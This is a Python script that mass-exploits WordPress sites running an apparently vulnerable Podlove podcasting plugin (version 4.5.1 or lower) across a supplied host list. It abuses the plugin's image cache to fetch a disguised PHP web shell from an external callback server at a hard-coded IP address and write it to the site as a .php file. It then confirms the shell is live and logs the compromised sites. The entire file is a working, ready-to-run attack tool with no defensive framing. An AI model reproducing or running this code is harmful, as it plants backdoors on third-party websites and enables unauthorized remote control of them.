#!/usr/bin/env python3
"""CVE-2026-13001 Podlove <=4.5.1 image-cache ext confusion -> write _original.php.
Uses callback http://103.69.197.44:8080/x.php?.png (GIF89a + 2mg shell).
Usage: podlove_fast.py <host<TAB>rank.tsv> [conc]
Output: podlove_hits.tsv (host, rank, ver, url, size, state)
"""
import asyncio, re, sys, random, string, hashlib, time
import httpx

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HDR = {"User-Agent": UA, "Accept": "text/html,application/xhtml+xml,*/*;q=0.8", "Accept-Language": "en-US,en;q=0.9"}
HERE = "/tmp/wpa/new"
OUT = HERE + "/podlove_hits.tsv"
SLUG = "podlove-podcasting-plugin-for-wordpress"
SRC = "http://103.69.197.44:8080/x.php?.png"
MARKERS = (b'name="password"', b"better call Saul", b"solevisible")


def vt(v):
    p = [int(x) for x in re.findall(r"\d+", str(v))[:3]]
    while len(p) < 3:
        p.append(0)
    return tuple(p)


async def RQ(c, method, url, **kw):
    for _ in range(2):
        try:
            return await asyncio.wait_for(c.request(method, url, **kw), timeout=20)
        except Exception:
            await asyncio.sleep(0.2)
    return None


def shell_ok(r):
    if r is None or r.status_code != 200:
        return False
    if "text/html" not in r.headers.get("content-type", "").lower():
        return False
    if r.headers.get("content-disposition"):
        return False
    t = r.content
    if len(t) < 400:
        return False
    return any(m in t for m in MARKERS)


def rec(host, rank, ver, url, size, state):
    line = "\t".join([host, str(rank), ver, url, str(size), state])
    with open(OUT, "a") as f:
        f.write(line + "\n")
    print("RES", line, flush=True)


async def one(c, sem, host, rank):
    async with sem:
        base = ver = None
        for scheme in ("https", "http"):
            b = f"{scheme}://{host}"
            r = await RQ(c, "GET", b + "/wp-content/plugins/" + SLUG + "/readme.txt")
            if r is not None and r.status_code == 200 and "podlove" in r.text[:2000].lower():
                m = re.search(r"Stable tag:\s*([0-9][0-9A-Za-z.\-]*)", r.text)
                if m:
                    v = vt(m.group(1)); ver = m.group(1)
                    if v > (4, 5, 1): return
                else:
                    ver = '?'
                base = b
                break
        if not base:
            return
        fname = "2mg" + "".join(random.choice(string.ascii_lowercase) for _ in range(5))
        hexu = SRC.encode().hex()
        purl = base + ("/?podlove_image_cache_url=%s&podlove_width=1&podlove_height=1&podlove_crop=0&podlove_file_name=%s" % (hexu, fname))
        r = await RQ(c, "GET", purl, follow_redirects=True)
        if r is None:
            return
        h = hashlib.md5((SRC + fname).encode()).hexdigest()
        su = base + "/wp-content/cache/podlove/%s/%s/%s_original.php" % (h[:2], h[2:], fname)
        g = await RQ(c, "GET", su)
        if not shell_ok(g):
            # maybe fetched, check once more after short wait (callback fetch latency)
            if g is not None and g.status_code == 200:
                await asyncio.sleep(3)
                g = await RQ(c, "GET", su)
            if not shell_ok(g):
                return
        rec(host, rank, ver, su, len(g.content), "PENDING30")
        await asyncio.sleep(30)
        g2 = await RQ(c, "GET", su)
        if shell_ok(g2):
            rec(host, rank, ver, su, len(g2.content), "OK30")
        else:
            rec(host, rank, ver, su, len(g.content), "DIED30")


async def main():
    src = sys.argv[1]
    conc = int(sys.argv[2]) if len(sys.argv) > 2 else 80
    rows = []
    for l in open(src):
        p = l.rstrip("\n").split("\t")
        if p and p[0].strip():
            rows.append((p[0].strip(), p[1] if len(p) > 1 else "0"))
    lim = httpx.Limits(max_connections=conc * 3, max_keepalive_connections=conc)
    sem = asyncio.Semaphore(conc)
    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=None, headers=HDR, limits=lim) as c:
        await asyncio.gather(*[one(c, sem, h, r) for h, r in rows])
    with open(HERE + "/podlove_fast.log", "a") as f:
        f.write("DONE rows=%d\n" % len(rows))
    print("DONE", len(rows), flush=True)


if __name__ == "__main__":
    asyncio.run(main())
